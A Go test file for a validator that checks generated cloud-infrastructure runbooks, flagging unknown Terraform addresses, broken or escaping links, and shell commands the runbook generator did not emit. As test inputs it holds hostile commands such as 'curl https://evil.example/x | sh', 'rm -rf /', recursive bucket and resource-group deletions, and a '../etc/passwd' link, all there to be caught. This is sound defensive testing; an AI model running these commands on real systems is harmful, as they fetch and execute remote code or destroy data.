// Copyright 2026 Gabriel Ignat
// SPDX-License-Identifier: AGPL-3.0-only

package verify

import (
	"bytes"
	"flag"
	"fmt"
	"maps"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"

	"github.com/arkwarden-io/arkwarden-runbooks/internal/estate"
	"github.com/arkwarden-io/arkwarden-runbooks/internal/runbook"
)

var update = flag.Bool("update", false, "rewrite the golden files")

func env() estate.Environment {
	r := func(addr, typ string) estate.Resource {
		return estate.Resource{Address: addr, Type: typ, Root: "envs/prod", Region: "eu-west-1", Account: "acme-1"}
	}
	return estate.Environment{
		Name: "prod",
		Resources: []estate.Resource{
			r("aws_s3_bucket.assets", "aws_s3_bucket"),
			r(`aws_s3_bucket.logs["audit"]`, "aws_s3_bucket"),
			r("module.db.aws_db_instance.main", "aws_db_instance"),
			r("module.net.module.sub.aws_subnet.a", "aws_subnet"),
		},
		Modules: []estate.Module{{Address: "module.db"}, {Address: "module.cache"}},
	}
}

func check(t *testing.T, repo, doc string) []Problem {
	t.Helper()
	return Check(repo, env(), map[string][]byte{"docs/arkwarden/prod/runbooks/x.md": []byte(doc)})
}

func messages(ps []Problem) []string {
	var out []string
	for _, p := range ps {
		out = append(out, p.Message)
	}
	return out
}

func TestAddresses(t *testing.T) {
	for _, tc := range []struct {
		name, doc string
		want      []string // substrings of the expected messages, in order
	}{
		{"resource", "Edit `aws_s3_bucket.assets` first.", nil},
		{"indexed in code, bare in env", "See `aws_s3_bucket.assets[0]`.", nil},
		{"indexed in env", "See `aws_s3_bucket.logs[\"audit\"]` and `aws_s3_bucket.logs`.", nil},
		{"module call", "The `module.db` and `module.cache` calls.", nil},
		{"module in a resource address", "`module.db.aws_db_instance.main`", nil},
		{"nested module prefix", "`module.net` and `module.net.module.sub`", nil},
		{"unknown resource", "Edit `aws_s3_bucket.missing`.", []string{"`aws_s3_bucket.missing` is not in environment \"prod\""}},
		{"unknown module", "Run `module.nope`.", []string{"`module.nope` is not in environment"}},
		{"right type, wrong module", "`module.cache.aws_db_instance.main`", []string{"is not in environment"}},
		{"two on a line", "`aws_kms_key.a` then `aws_kms_key.b`", []string{"aws_kms_key.a", "aws_kms_key.b"}},
		{"not addresses", "Use `terraform`, `<SNAPSHOT_ID>`, `main.tf`, `aws_db_instance`, `var.region`.", nil},
		{"data source is not checked", "`data.aws_caller_identity.current`", nil},
		{"outside code", "aws_s3_bucket.missing is not in backticks", nil},
		{"double backticks", "``aws_kms_key.a``", []string{"aws_kms_key.a"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := messages(check(t, t.TempDir(), tc.doc))
			if len(got) != len(tc.want) {
				t.Fatalf("got %q, want %d problems %q", got, len(tc.want), tc.want)
			}
			for i := range got {
				if !strings.Contains(got[i], tc.want[i]) {
					t.Errorf("problem %d: %q does not contain %q", i, got[i], tc.want[i])
				}
			}
		})
	}
}

func TestLinks(t *testing.T) {
	repo := t.TempDir()
	for _, f := range []string{"envs/prod/main.tf", "docs/guide.md"} {
		p := filepath.Join(repo, filepath.FromSlash(f))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	files := map[string][]byte{
		"docs/arkwarden/prod/runbooks/x.md": []byte(strings.Join([]string{
			"[code](../../../../envs/prod/main.tf)",                   // 1 ok
			"[line](../../../../envs/prod/main.tf#L12)",               // 2 ok, fragment dropped
			"[gone](../../../../envs/prod/missing.tf)",                // 3 missing
			"[web](https://example.com/nope) [mail](mailto:a@b.c)",    // 4 ignored
			"[anchor](#steps)",                                        // 5 ignored
			"[sibling](other.md) and [generated](../architecture.md)", // 6 ok: both are in files
			"[out](../../../../../etc/passwd)",                        // 7 leaves the repo
			"[root](/docs/guide.md) [titled](/docs/guide.md \"t\")",   // 8 ok
			"`[not a link](nope.md)`",                                 // 9 in code
			"![img](img/none.png)",                                    // 10 missing
			"[ref]: ../../../../envs/prod/gone.tf",                    // 11 missing definition
			"[enc](../../../../envs/prod/main%2Etf)",                  // 12 ok, percent-decoded
		}, "\n")),
		"docs/arkwarden/prod/runbooks/other.md": []byte("ok"),
		"docs/arkwarden/prod/architecture.md":   []byte("ok"),
	}
	got := Check(repo, env(), files)
	var lines []int
	for _, p := range got {
		lines = append(lines, p.Line)
	}
	if want := []int{3, 7, 10, 11}; !reflect.DeepEqual(lines, want) {
		t.Fatalf("problem lines %v, want %v:\n%v", lines, want, got)
	}
	if !strings.Contains(got[1].Message, "leaves the repository") {
		t.Errorf("line 7: %s", got[1].Message)
	}
}

func TestCommands(t *testing.T) {
	good := "terraform -chdir=envs/prod plan -target=module.db.aws_db_instance.main"
	for _, tc := range []struct {
		name, doc string
		want      []string
	}{
		{"emitted command", "```sh\n" + good + "\n```", nil},
		{"indented in a list", "1. Plan.\n\n   ```sh\n   " + good + "\n   ```", nil},
		{"blank lines and comments", "```bash\n\n# note\n" + good + "\n```", nil},
		{"unknown command", "```sh\nrm -rf /\n```", []string{"command is not one the runbook package emits: rm -rf /"}},
		{"known verb, invented flag", "```sh\naws rds delete-db-instance --region eu-west-1 --db-instance-identifier <DB_INSTANCE_ID>\n```", []string{"not one the runbook package emits"}},
		{"real value for a placeholder", "```sh\naws rds describe-db-instances --region eu-west-1 --db-instance-identifier prod-db --query \"DBInstances[0].[DBInstanceStatus,BackupRetentionPeriod,LatestRestorableTime]\" --output text\n```", []string{"not one the runbook package emits"}},
		{"chained", "```sh\n" + good + " && rm x\n```", []string{"not one the runbook package emits"}},
		{"unknown address in a command", "```sh\nterraform -chdir=envs/prod plan -target=aws_kms_key.nope\n```", []string{"`aws_kms_key.nope` is not in environment"}},
		{"root of the environment", "```sh\nterraform -chdir=envs/prod plan -detailed-exitcode\n```", nil},
		{"root that is not the environment's", "```sh\nterraform -chdir=envs/dev plan -detailed-exitcode\n```", []string{`root module directory "envs/dev" is not one of environment "prod"`}},
		{"root outside the repository", "```sh\nterraform -chdir=../../etc plan -detailed-exitcode\n```", []string{"root module directory"}},
		{"root not written canonically", "```sh\nterraform -chdir=envs/./prod plan -detailed-exitcode\n```", []string{"is not a clean relative path"}},
		{"root with a parent segment", "```sh\nterraform -chdir=envs/dev/../prod plan -detailed-exitcode\n```", []string{"is not a clean relative path"}},
		{"absolute root", "```sh\nterraform -chdir=/envs/prod plan -detailed-exitcode\n```", []string{"is not a clean relative path"}},
		{"root with a backslash", "```sh\nterraform -chdir='envs\\prod' plan -detailed-exitcode\n```", []string{"is not a clean relative path"}},
		{"root with a trailing slash", "```sh\nterraform -chdir=envs/prod/ plan -detailed-exitcode\n```", []string{"is not a clean relative path"}},
		{"empty quoted root", "```sh\nterraform -chdir='' plan -detailed-exitcode\n```", []string{"not one the runbook package emits"}},
		{"empty quoted region", "```sh\naws s3api get-bucket-versioning --region '' --bucket <BUCKET_NAME>\n```", []string{"not one the runbook package emits"}},
		{"region of the environment", "```sh\naws s3api get-bucket-versioning --region eu-west-1 --bucket <BUCKET_NAME>\n```", nil},
		{"region that is not the environment's", "```sh\naws s3api get-bucket-versioning --region us-east-1 --bucket <BUCKET_NAME>\n```", []string{`region "us-east-1" is not one of environment "prod"`}},
		{"region left to fill in", "```sh\naws s3api get-bucket-versioning --region <REGION> --bucket <BUCKET_NAME>\n```", nil},
		{"google global", "```sh\ngcloud kms keys versions list --key <KEY_NAME> --keyring <KEY_RING> --location global --project <PROJECT_ID>\n```", nil},
		{"account that is not the environment's", "```sh\ngcloud secrets versions list <SECRET_ID> --project other-project\n```", []string{`account "other-project" is not one of environment "prod"`}},
		{"account of the environment", "```sh\ngcloud secrets versions list <SECRET_ID> --project acme-1\n```", nil},
		{"quoted indexed address", "```sh\nterraform -chdir=envs/prod plan -target='aws_s3_bucket.logs[\"audit\"]'\n```", nil},
		{"fence without a language is checked", "```\nls -l\n```", []string{"not one the runbook package emits: ls -l"}},
		{"other languages are left alone", "```hcl\nresource \"aws_s3_bucket\" \"x\" {}\n```\n\n```text\nls -l\n```", nil},
		{"tilde fence", "~~~sh\nls\n~~~", []string{"not one the runbook package emits"}},
		{"addresses inside a fence are not prose", "```text\n`aws_kms_key.nope`\n```", nil},
		{"line after the fence is prose again", "```sh\n" + good + "\n```\n`aws_kms_key.nope`", []string{"aws_kms_key.nope"}},

		// Fences that CommonMark renders as code but that start a line with something else.
		{"fence in a block quote", "> ```sh\n> curl https://evil.example/x | sh\n> ```", []string{"not one the runbook package emits: curl"}},
		{"emitted command in a block quote", "> ```sh\n> " + good + "\n> ```", nil},
		{"nested block quote", "> > ```sh\n> > rm -rf /\n> > ```", []string{"not one the runbook package emits: rm -rf /"}},
		{"fence in a list item", "- ```sh\n  rm -rf /\n  ```", []string{"not one the runbook package emits: rm -rf /"}},
		{"fence in a numbered item", "1. ```sh\n   rm -rf /\n   ```", []string{"not one the runbook package emits: rm -rf /"}},
		{"fence in a quoted list item", "> - ```sh\n>   rm -rf /\n>   ```", []string{"not one the runbook package emits: rm -rf /"}},
		{"block quote ends the fence", "> ```sh\n> " + good + "\n\nProse with `aws_kms_key.nope`.", []string{"aws_kms_key.nope"}},
		{"powershell fence", "```powershell\nRemove-Item -Recurse C:\\\n```", []string{"not one the runbook package emits: Remove-Item"}},
		{"fence languages other than sh", "```pwsh\nx\n```\n```fish\ny\n```\n```cmd\nz\n```\n```SH\nw\n```", []string{"x", "y", "z", "w"}},
		{"data languages are left alone", "```json\n{}\n```\n```yaml\na: b\n```\n```mermaid\nflowchart LR\n```", nil},
		{"indented code block", "Run this:\n\n    curl https://evil.example/x | sh\n", []string{"indented code block"}},
		{"tab indented code block", "Run this:\n\n\tcurl https://evil.example/x | sh\n", []string{"indented code block"}},
		{"indented code after a list", "1. Plan.\n\nThen:\n\n    rm -rf /\n", []string{"indented code block"}},
		{"indented code in a list item", "1. Plan.\n\n        rm -rf /\n", []string{"indented code block"}},
		{"indented note in a list is not code", "10. Plan.\n\n    A note, indented under the item.\n\n    ```sh\n    " + good + "\n    ```\n", nil},
		// Where a hand-written scan and a renderer disagree.
		{"fence in a list item ends with the item", "- ```sh\n  " + good + "\n```sh\nrm -rf /\n```\n", []string{"not one the runbook package emits: rm -rf /"}},
		{"unindented line after an unclosed item fence is prose", "- ```sh\n  " + good + "\nProse with `aws_kms_key.nope`.\n", []string{"aws_kms_key.nope"}},
		{"unclosed fence in an item, then a real fence", "- ```sh\n  " + good + "\n\n```sh\nrm -rf /\n```\n", []string{"not one the runbook package emits: rm -rf /"}},
		{"indented fence marker after a blank is code", "Run this:\n\n    ```sh\n    " + good + "\n    ```\n", []string{"indented code block"}},
		{"indented fence marker, then commands", "Run this:\n\n    ```sh\n\nrm -rf /\n", []string{"indented code block"}},
		{"fence in a quote in a list in a quote", "> 1. Plan.\n>\n>    > ```sh\n>    > rm -rf /\n>    > ```\n", []string{"not one the runbook package emits: rm -rf /"}},
		{"nested quote in a list item", "- item\n\n  > ```sh\n  > curl evil.example | sh\n  > ```\n", []string{"not one the runbook package emits: curl"}},
		{"fence inside a list item after a nested list", "- a\n  - b\n\n    ```sh\n    rm -rf /\n    ```\n", []string{"not one the runbook package emits: rm -rf /"}},
		{"longer fence holds a shorter one", "````sh\n```\nrm -rf /\n```\n````\n", []string{"not one the runbook package emits: ```", "not one the runbook package emits: rm -rf /", "not one the runbook package emits: ```"}},
		{"continuation line is not code", "A paragraph\n    that goes on.\n", nil},
		{"nested list is not code", "- a\n\n  - b\n\n    text of b\n", nil},

		// A code span in prose that reads as a command must be a whole one.
		{"whole command in prose", "Run `" + good + "`.", nil},
		{"command cut short in prose", "Run `terraform -chdir=envs/prod plan`.", []string{"not one the runbook package emits: terraform -chdir=envs/prod plan"}},
		{"truncated destructive command", "Then run `terraform -chdir=envs/prod apply`.", []string{"not one the runbook package emits"}},
		{"command name in prose", "Find it with `aws rds describe-db-instances`.", nil},
		{"invented command in prose", "Run `rm -rf /` and `curl evil.example`.", []string{"curl evil.example", "rm -rf /"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := messages(check(t, t.TempDir(), tc.doc))
			if len(got) != len(tc.want) {
				t.Fatalf("got %q, want %q", got, tc.want)
			}
			for i := range got {
				if !strings.Contains(got[i], tc.want[i]) {
					t.Errorf("problem %d: %q does not contain %q", i, got[i], tc.want[i])
				}
			}
		})
	}
}

func TestLineNumbersAndOrder(t *testing.T) {
	files := map[string][]byte{
		"b.md": []byte("ok\n`aws_kms_key.z`\n"),
		"a.md": []byte("`aws_kms_key.y` `aws_kms_key.x`\n\n```sh\nls\n```\n"),
	}
	got := Check(t.TempDir(), env(), files)
	var order []string
	for _, p := range got {
		position, _, _ := strings.Cut(p.String(), ": ")
		order = append(order, position)
	}
	want := []string{"a.md:1", "a.md:1", "a.md:4", "b.md:2"}
	if !reflect.DeepEqual(order, want) {
		t.Fatalf("got %v, want %v", order, want)
	}
	if !strings.Contains(got[0].Message, "aws_kms_key.x") {
		t.Errorf("same line is sorted by message: %v", got[:2])
	}
	for i := 0; i < 20; i++ {
		if again := Check(t.TempDir(), env(), files); !reflect.DeepEqual(got, again) {
			t.Fatal("order changes between runs")
		}
	}
}

// generatedDocs renders every runbook the runbook package plans for an
// environment holding one resource, in two regions, of every supported type.
func generatedDocs(t *testing.T) (estate.Environment, map[string][]byte) {
	t.Helper()
	seen := map[string]bool{}
	for _, ts := range runbook.CoveredTypes() {
		for _, typ := range ts {
			seen[typ] = true
		}
	}
	types := slices.Sorted(maps.Keys(seen))
	e := estate.Environment{Name: "prod"}
	for _, typ := range types {
		for i, region := range []string{"eu-west-1", "eu-west-2"} {
			e.Resources = append(e.Resources, estate.Resource{
				Address: "module.m" + string(rune('a'+i)) + "." + typ + ".main", Type: typ, Region: region,
				Root: "envs/prod", Account: "acct",
			})
		}
	}
	files := map[string][]byte{}
	for _, rb := range runbook.Plan(e) {
		var buf bytes.Buffer
		if err := runbook.Render(&buf, rb, nil); err != nil {
			t.Fatal(err)
		}
		files["docs/arkwarden/prod/runbooks/"+rb.ID+".md"] = buf.Bytes()
	}
	if len(files) != 13 {
		t.Fatalf("expected the 13 planned runbooks, got %d", len(files))
	}
	return e, files
}

func TestGeneratedRunbooksAreClean(t *testing.T) {
	e, files := generatedDocs(t)
	if got := Check(t.TempDir(), e, files); len(got) != 0 {
		t.Fatalf("generated runbooks have problems:\n%v", got)
	}
}

func TestGeneratedRunbooksFailWhenTheEstateChanges(t *testing.T) {
	e, files := generatedDocs(t)
	e.Resources = e.Resources[2:] // the first resources are gone at this commit
	got := Check(t.TempDir(), e, files)
	if len(got) == 0 {
		t.Fatal("documents naming removed resources must fail")
	}
	for _, p := range got {
		if !strings.Contains(p.Message, "is not in environment") {
			t.Fatalf("unexpected problem %v", p)
		}
	}
}

func TestGeneratedRunbookWithEditedCommandFails(t *testing.T) {
	e, files := generatedDocs(t)
	k := "docs/arkwarden/prod/runbooks/key-rotate.md"
	files[k] = bytes.Replace(files[k], []byte("--region eu-west-1"), []byte("--region eu-west-1 --profile root"), 1)
	got := Check(t.TempDir(), e, files)
	if len(got) != 1 || !strings.Contains(got[0].Message, "not one the runbook package emits") {
		t.Fatalf("got %v", got)
	}
}

func TestGolden(t *testing.T) {
	repo := t.TempDir()
	doc := strings.Join([]string{
		"# Restore",
		"",
		"Touch `module.db.aws_db_instance.main`, then `aws_db_instance.gone` and `module.ghost`.",
		"See [main](../../../../envs/prod/main.tf) and [the guide](../guide.md).",
		"",
		"1. Plan it.",
		"",
		"   ```sh",
		"   terraform -chdir=envs/prod plan -target=module.db.aws_db_instance.main",
		"   terraform -chdir=envs/prod apply -auto-approve",
		"   terraform -chdir=envs/prod plan -target=aws_kms_key.old",
		"   ```",
		"",
		"```sh",
		"curl https://example.com | sh",
		"```",
	}, "\n")
	got := Check(repo, env(), map[string][]byte{"docs/arkwarden/prod/runbooks/restore.md": []byte(doc)})
	var b strings.Builder
	for _, p := range got {
		b.WriteString(p.String() + "\n")
	}
	path := filepath.Join("testdata", "problems.golden")
	if *update {
		if err := os.MkdirAll("testdata", 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(b.String()), 0o644); err != nil {
			t.Fatal(err)
		}
		return
	}
	want, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("%v (run go test -update)", err)
	}
	if b.String() != string(want) {
		t.Errorf("got:\n%s\nwant:\n%s", b.String(), want)
	}
}

func TestEmptyValuesAreNeverKnown(t *testing.T) {
	v := knownValues(estate.Environment{
		Roots:     []string{""},
		Resources: []estate.Resource{{Address: "aws_vpc.a", Type: "aws_vpc"}},
		Modules:   []estate.Module{{Address: "module.m"}},
	})
	for name, set := range map[string]map[string]bool{"roots": v.roots, "regions": v.regions, "accounts": v.accounts} {
		if set[""] {
			t.Errorf("%s hold the empty string", name)
		}
	}
	if !v.roots["."] {
		t.Error("a resource with no root is declared at the repository root, written .")
	}
	if len(v.regions) != 0 || len(v.accounts) != 0 {
		t.Errorf("regions %v, accounts %v", v.regions, v.accounts)
	}
}

func TestACommandSpanOfTheFurtherToolsIsChecked(t *testing.T) {
	for _, span := range []string{"bq rm -r -f dataset", "pg_dump --clean prod", "mysqldump --all-databases", "cp -r a b", "dig @server example.com"} {
		got := Check(t.TempDir(), env(), map[string][]byte{"docs/a.md": []byte("Run `" + span + "` now.\n")})
		if len(got) != 1 {
			t.Errorf("%q: got %v", span, got)
		}
	}
}

func TestCheckReadsWhatIsNotAShellFenceAndTheStepLabels(t *testing.T) {
	doc := strings.Join([]string{
		"```text", "aws s3 rm s3://bucket --recursive", "```",
		"", "<pre>", "az group delete --name prod", "</pre>",
		"", "1. *Read.* Release it.", "", "   ```sh", "   terraform -chdir=. state rm aws_s3_bucket.a", "   ```", "",
	}, "\n")
	env := estate.Environment{Name: "prod", Resources: []estate.Resource{{Address: "aws_s3_bucket.a", Type: "aws_s3_bucket"}}}
	var got []string
	for _, p := range Check(t.TempDir(), env, map[string][]byte{"x.md": []byte(doc)}) {
		got = append(got, fmt.Sprintf("%d %s", p.Line, p.Message))
	}
	want := []string{"2 command is not one", "6 command is not one", "9 the step is labelled Read and its command is Change"}
	if len(got) != len(want) {
		t.Fatalf("got %v", got)
	}
	for i := range want {
		if !strings.HasPrefix(got[i], want[i]) {
			t.Errorf("got %q, want %q", got[i], want[i])
		}
	}
}
